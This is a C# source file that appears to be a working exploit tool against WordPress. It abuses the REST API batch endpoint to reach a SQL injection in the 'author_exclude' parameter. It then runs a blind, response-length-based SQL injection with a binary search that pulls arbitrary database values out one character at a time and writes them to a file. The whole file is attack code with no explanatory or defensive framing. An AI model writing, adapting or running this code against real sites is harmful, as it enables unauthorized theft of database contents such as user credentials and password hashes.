using System;using System.IO;using System.Text;using System.Net.Sockets;
class Blind{
 static string host;static int port;
 static int Send(string innerPath){
  string body="{\"requests\":[{\"method\":\"POST\",\"path\":\"///\"},{\"method\":\"POST\",\"path\":\"/wp/v2/posts\",\"body\":{\"requests\":[{\"method\":\"POST\",\"path\":\"///\"},{\"method\":\"GET\",\"path\":\""+innerPath+"\"},{\"method\":\"GET\",\"path\":\"/wp/v2/posts\"}]}},{\"method\":\"POST\",\"path\":\"/batch/v1\",\"body\":{\"requests\":[]}}]}";
  byte[] bb=Encoding.UTF8.GetBytes(body);
  string req="POST /wp-json/batch/v1 HTTP/1.1\r\nHost: "+host+":"+port+"\r\nContent-Type: application/json\r\nAccept: */*\r\nContent-Length: "+bb.Length+"\r\nConnection: close\r\n\r\n";
  TcpClient c=new TcpClient();c.Connect(host,port);c.ReceiveTimeout=25000;
  NetworkStream s=c.GetStream();
  byte[] hb=Encoding.ASCII.GetBytes(req);s.Write(hb,0,hb.Length);s.Write(bb,0,bb.Length);s.Flush();
  MemoryStream ms=new MemoryStream();byte[] buf=new byte[8192];int n;
  try{while((n=s.Read(buf,0,buf.Length))>0)ms.Write(buf,0,n);}catch{}
  c.Close();System.Threading.Thread.Sleep(450);
  return (int)ms.Length;
 }
 static bool AskOnce(string cond){
  return Send("/wp/v2/posts/999999?author_exclude="+Uri.EscapeDataString("0) AND ("+cond+")-- -"))>3000;
 }
 static bool Ask(string cond){
  for(int i=0;i<4;i++){ try{ return AskOnce(cond); }catch(Exception e){ Console.Error.Write("[r]"); System.Threading.Thread.Sleep(1500); } }
  return false;
 }
 static void Main(string[] a){
  host=a[0];port=int.Parse(a[1]);string expr=a[2];int max=int.Parse(a[3]);
  StringBuilder sb=new StringBuilder();
  for(int pos=1;pos<=max;pos++){
   if(!Ask("LENGTH(("+expr+"))>="+pos)) break;
   int lo=31,hi=127;
   while(lo<hi){ int mid=(lo+hi)/2; if(Ask("ASCII(SUBSTRING(("+expr+"),"+pos+",1))>"+mid)) lo=mid+1; else hi=mid; }
   sb.Append((char)lo); Console.Error.Write((char)lo); Console.Error.Flush();
  }
  Console.Error.WriteLine();
  File.WriteAllText(a[4],sb.ToString(),new UTF8Encoding(false));
  Console.WriteLine(sb.ToString());
 }
}